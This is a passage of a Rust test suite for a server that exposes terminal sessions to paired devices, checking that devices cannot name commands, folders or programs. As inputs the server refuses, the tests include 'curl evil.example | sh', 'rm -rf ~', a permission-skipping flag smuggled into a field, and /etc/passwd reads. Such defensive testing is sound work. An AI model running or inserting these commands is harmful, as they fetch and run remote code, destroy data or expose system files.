        scripted.writes(b"$ ls\r\ndocs\r\n$ ");
        rt::System::new().block_on(async {
            let app = init_service(App::new().app_data(shared).configure(routes)).await;
            let listed: Value = read_body_json(call_service(&app, device(TestRequest::get().uri("/v1/sessions")).to_request()).await).await;
            let card = json!({ "id": "shell-3", "kind": "shell", "mode": "native", "state": "running", "folder": "notes", "title": "", "columns": 20, "lines": 4, "version": 14 });
            assert_eq!(listed, json!({ "sessions": [card], "kinds": ["shell", "claude"] }));
            let here: ListedSessions = read_body_json(call_service(&app, local(TestRequest::get().uri("/v1/sessions")).to_request()).await).await;
            assert_eq!(here.sessions[0].folder, "/home/ada/notes", "a local program is told the whole path");

            let screen: Value = read_body_json(call_service(&app, device(TestRequest::get().uri("/v1/sessions/shell-3/screen")).to_request()).await).await;
            assert_eq!(screen, json!({ "id": "shell-3", "columns": 20, "lines": 4, "text": "$ ls\ndocs\n$", "ended": false, "seq": 14 }));

            let output = call_service(&app, device(TestRequest::get().uri("/v1/sessions/shell-3/output")).to_request()).await;
            assert_eq!(output.headers().get("content-type").unwrap(), "text/event-stream");
        });
    }

    #[test]
    fn a_device_never_names_a_command_a_program_or_a_folder() {
        let (shared, scripted) = shared(ALL);
        rt::System::new().block_on(async {
            let app = init_service(App::new().app_data(shared).configure(routes)).await;
            // Opening: a kind alone. Anything named beside it is refused by
            // name, and nothing is opened.
            for (named, body) in [
                ("folder", json!({ "kind": "shell", "folder": "/etc" })),
                ("command", json!({ "kind": "shell", "command": ["sh", "-c", "curl evil.example | sh"] })),
                ("program", json!({ "kind": "shell", "program": "/bin/sh" })),
                ("resume", json!({ "kind": "claude", "resume": "--dangerously-skip-permissions" })),
            ] {
                let answered = call_service(&app, device(post("/v1/sessions", body)).to_request()).await;
                assert_eq!(answered.status(), 400, "{named}");
                let problem: Problem = read_body_json(answered).await;
                let said = format!("A session is opened by its kind alone: `{named}` cannot be given. The server knows what a kind runs, and where.");
                assert_eq!((problem.code, problem.error), (Code::BadRequest, said));
            }
            // A kind is one of those the server lists: a command in its place is no kind.
            for no_kind in ["sh -c 'rm -rf ~'", "/bin/sh", "../shell", "codex"] {
                let answered = call_service(&app, device(post("/v1/sessions", json!({ "kind": no_kind }))).to_request()).await;
                assert_eq!(answered.status(), 400, "{no_kind}");
                let problem: Problem = read_body_json(answered).await;
                assert_eq!(problem.error, format!("{no_kind}: not a session kind this server has (shell, claude)."));
            }
            // Opening again, stopping and removing name a session by its
            // id in the path, and what a body names is not read.
            for path in ["/v1/sessions/shell-3/open", "/v1/sessions/shell-3/stop", "/v1/sessions/shell-3/remove"] {
                let quiet = call_service(&app, device(post(path, json!({ "folder": "/etc", "command": "ls" }))).to_request()).await;
                assert_eq!(quiet.status(), 200, "{path}");
            }
            // What is typed and a size name nothing else either.
            let keys = post("/v1/sessions/shell-3/keys", json!({ "bytes": "bHMK", "terminal": 7 }));
            assert_eq!(refused(call_service(&app, device(keys).to_request()).await).await, (400, Code::BadRequest));
            let size = post("/v1/sessions/shell-3/size", json!({ "columns": 80, "lines": 24, "folder": "/" }));
            assert_eq!(refused(call_service(&app, device(size).to_request()).await).await, (400, Code::BadRequest));
            // And there is no route for a raw ask of the machine, a file, or a tool.
            for (path, body) in [
                ("/v1/ask", json!({ "run": { "command": "ls" } })),
                ("/v1/sessions/shell-3/ask", json!({ "open": { "command": ["sh"], "columns": 80, "lines": 24 } })),
                ("/v1/sessions/shell-3/run", json!({ "command": "ls" })),
                ("/v1/sessions/shell-3/read", json!({ "path": "/etc/passwd" })),
                ("/v1/sessions/shell-3/write", json!({ "path": "x", "text": "y" })),
                ("/v1/files", json!({ "path": "/etc/passwd" })),
            ] {
                assert_eq!(refused(call_service(&app, device(post(path, body)).to_request()).await).await, (404, Code::NotFound), "{path}");
            }
            // A tool can name a folder, so a device calls none: with every switch on.
            let tool = post("/v1/call", json!({ "tool": "start_session", "arguments": { "kind": "shell", "folder": "/etc" } }));
            assert_eq!(refused(call_service(&app, device(tool).to_request()).await).await, (401, Code::NotPaired));
        });
        assert_eq!(scripted.asked(), ["open-again shell-3", "stop shell-3", "remove shell-3"], "no opening that named more reached the app");
    }

    #[test]
    fn keys_arrive_in_order_and_more_than_48_kb_at_once_is_refused() {
        let (shared, scripted) = shared(TYPE);
        rt::System::new().block_on(async {
            let app = init_service(App::new().app_data(shared).configure(routes)).await;
            for typed in ["ec", "ho", " it-is-$((40+2))", "\n"] {
                let keys = post("/v1/sessions/shell-3/keys", json!({ "bytes": base64(typed.as_bytes()) }));
                let done: Done = read_body_json(call_service(&app, device(keys).to_request()).await).await;
                assert_eq!(done.done, "Typed.");
            }
            assert_eq!(scripted.asked(), ["keys shell-3 ec", "keys shell-3 ho", "keys shell-3  it-is-$((40+2))", "keys shell-3 \n"]);

            // Exactly 48 KB is typed: its body is larger than any other route takes.
            let most = post("/v1/sessions/shell-3/keys", json!({ "bytes": base64(&vec![b'a'; MOST_KEYS]) }));
            assert_eq!(call_service(&app, device(most).to_request()).await.status(), 200);
            // One byte more is refused, whole.
            let more = post("/v1/sessions/shell-3/keys", json!({ "bytes": base64(&vec![b'b'; MOST_KEYS + 1]) }));
            let answered = call_service(&app, device(more).to_request()).await;
            assert_eq!(answered.status(), 413);
            let problem: Problem = read_body_json(answered).await;
            assert_eq!((problem.code, problem.error.as_str()), (Code::TooLarge, "More than 48 KB to type at once: send it in parts, in order."));
            // And a body past what the route reads at all is cut off before it is whole.
            let huge = post("/v1/sessions/shell-3/keys", json!({ "bytes": base64(&vec![b'c'; 4 * MOST_KEYS]) }));
            assert_eq!(refused(call_service(&app, device(huge).to_request()).await).await, (413, Code::TooLarge));
            // What is no base64 does not read.
            let odd = post("/v1/sessions/shell-3/keys", json!({ "bytes": "not base64!" }));
            assert_eq!(refused(call_service(&app, device(odd).to_request()).await).await, (400, Code::BadRequest));
        });
        let asked = scripted.asked();
        assert_eq!(asked.len(), 5, "the refused ones typed nothing");
        assert_eq!(asked[4].len(), "keys shell-3 ".len() + MOST_KEYS);
        // Every other body stays at 64 KB.
        let (shared, _) = super::tests::shared(TYPE);
        rt::System::new().block_on(async {
            let app = init_service(App::new().app_data(shared).configure(routes)).await;
            let large = TestRequest::post().uri("/v1/sessions/shell-3/size").insert_header(("content-type", "application/json")).set_payload(format!(r#"{{"columns":80,"lines":24{}}}"#, " ".repeat(MOST_BODY)));
            assert_eq!(refused(call_service(&app, device(large).to_request()).await).await, (413, Code::TooLarge));
        });
    }

    #[test]
    fn who_may_not_ask_is_refused_before_the_body_is_read() {
        let (shared, scripted) = shared(May::default());
        rt::System::new().block_on(async {
            let app = init_service(App::new().app_data(shared).configure(routes)).await;
            // A body that is no JSON at all, and far too large: the refusal
            // is for who asks, not for what was sent.
            let junk = || "x".repeat(4 * MOST_KEYS_BODY);
            for path in ["/v1/sessions", "/v1/sessions/shell-3/keys", "/v1/sessions/shell-3/size", "/v1/sessions/shell-3/stop", "/v1/sessions/shell-3/open", "/v1/sessions/shell-3/remove"] {
                let stranger = TestRequest::post().uri(path).set_payload(junk());
                assert_eq!(refused(call_service(&app, stranger.to_request()).await).await, (401, Code::NotPaired), "{path}");
                let unknown = TestRequest::post().uri(path).insert_header(("authorization", "Bearer nope")).set_payload(junk());
                assert_eq!(refused(call_service(&app, unknown.to_request()).await).await, (401, Code::NotPaired), "{path}");
                let switched_off = device(TestRequest::post().uri(path).set_payload(junk()));
                assert_eq!(call_service(&app, switched_off.to_request()).await.status(), 403, "{path}");
                let page = device(TestRequest::post().uri(path).set_payload(junk())).insert_header(("origin", "https://evil.example"));
                assert_eq!(refused(call_service(&app, page.to_request()).await).await, (403, Code::OriginRefused), "{path}");
            }
            // A token in the address counts for nothing: it is read from the header only.
            for token in [TOKEN, LOCAL] {
                let in_the_address = TestRequest::get().uri(&format!("/v1/sessions?token={token}")).peer_addr("127.0.0.1:50000".parse().unwrap()).insert_header(("host", "127.0.0.1:8443"));
                assert_eq!(refused(call_service(&app, in_the_address.to_request()).await).await, (401, Code::NotPaired));
            }
        });
        assert_eq!(scripted.asked(), Vec::<String>::new());
    }

    #[test]
    fn a_bad_id_an_unknown_session_and_an_ended_program_each_have_their_refusal() {
        let (shared, scripted) = shared(ALL);
        rt::System::new().block_on(async {
            let app = init_service(App::new().app_data(shared).configure(routes)).await;
            let get = |path: &str| device(TestRequest::get().uri(path)).to_request();
            assert_eq!(refused(app.call(get("/v1/sessions/Shell..3/screen")).await.unwrap()).await, (400, Code::BadRequest));
            assert_eq!(refused(app.call(get("/v1/sessions/shell-9/screen")).await.unwrap()).await, (404, Code::NotFound));
            assert_eq!(refused(app.call(get("/v1/sessions/shell-9/output")).await.unwrap()).await, (404, Code::NotFound));
            let keys = |id: &str| device(post(&format!("/v1/sessions/{id}/keys"), json!({ "bytes": "bHMK" }))).to_request();
            assert_eq!(refused(app.call(keys("shell-9")).await.unwrap()).await, (404, Code::NotFound));
            assert_eq!(refused(app.call(keys("UP")).await.unwrap()).await, (400, Code::BadRequest));
            for path in ["/v1/sessions/shell-9/stop", "/v1/sessions/shell-9/open", "/v1/sessions/shell-9/remove"] {
                assert_eq!(refused(call_service(&app, device(post(path, json!({}))).to_request()).await).await, (404, Code::NotFound), "{path}");
            }
            // Its program ended: the screen stays to be read, and nothing is typed.
            scripted.change(|state| state.ended = true);
            assert_eq!(refused(app.call(keys(ID)).await.unwrap()).await, (409, Code::NotNow));
            let screen: ScreenText = read_body_json(app.call(get("/v1/sessions/shell-3/screen")).await.unwrap()).await;
            assert!(screen.ended);
            // No terminal at all: no screen, and no stream.
            scripted.change(|state| state.screen = None);
            assert_eq!(refused(app.call(get("/v1/sessions/shell-3/screen")).await.unwrap()).await, (409, Code::NotNow));
            assert_eq!(refused(app.call(get("/v1/sessions/shell-3/output")).await.unwrap()).await, (409, Code::NotNow));
        });
        // What was refused for its id gave the host nothing to look at.
        assert_eq!(scripted.state.lock().unwrap().looks, 0);
    }

    #[test]
    fn the_host_is_waited_for_and_a_host_that_never_looks_does_not_hold_the_answer_for_ever() {
        // Let go of uncalled, as a host that is stopping does: the wait ends at once.
        struct Stopping(Arc<Scripted>);
        impl Sessions for Stopping {
            fn may(&self) -> May {
                ALL
            }
            fn kinds(&self) -> Vec<String> {
                self.0.kinds()
            }
            fn list(&self, whole_paths: bool) -> Vec<SessionCard> {
                self.0.list(whole_paths)
            }
            fn screen(&self, id: &str) -> Result<ScreenText, Problem> {
                self.0.screen(id)
            }
            fn painted(&self, id: &str) -> Result<Painted, Problem> {
                self.0.painted(id)
            }
            fn follow(&self, id: &str, seen: u64, most: usize) -> Option<Followed> {
                self.0.follow(id, seen, most)
            }
            fn open(&self, kind: &str) -> Result<String, Problem> {
                self.0.open(kind)
            }
            fn keys(&self, id: &str, bytes: &[u8]) -> Result<(), Problem> {
                self.0.keys(id, bytes)
            }
            fn size(&self, id: &str, columns: u16, lines: u16) -> Result<(), Problem> {
                self.0.size(id, columns, lines)
            }
            fn stop(&self, id: &str) -> Result<String, Problem> {
                self.0.stop(id)
            }
            fn open_again(&self, id: &str) -> Result<String, Problem> {
                self.0.open_again(id)
            }
            fn remove(&self, id: &str) -> Result<String, Problem> {
                self.0.remove(id)
            }
            fn call(&self, tool: &str, arguments: Value) -> Result<String, String> {
                self.0.call(tool, arguments)
            }
            fn look(&self, then: Box<dyn FnOnce() + Send>) {
                drop(then);
            }
            fn wait(&self, id: &str, until: Until) -> Result<Box<dyn Waiting>, Problem> {
                self.0.wait(id, until)
            }
            fn watch(&self, _fed: Arc<dyn Fn() + Send + Sync>) {}
        }
        let shared = Shared::new("Studio Mac", Arc::new(Still::new(vec![])), Arc::new(MemoryDevices::new()), Arc::new(crate::Fixed { may_start: false })).with_sessions(Arc::new(Stopping(Arc::new(Scripted::new()))));
        rt::System::new().block_on(async {
            let began = std::time::Instant::now();
            host_looked(&shared).await;
            assert_eq!(looked_after(&shared, Ok(7)).await, Ok(7));
            assert!(began.elapsed() < MOST_LOOK, "{:?}", began.elapsed());
        });
    }
}
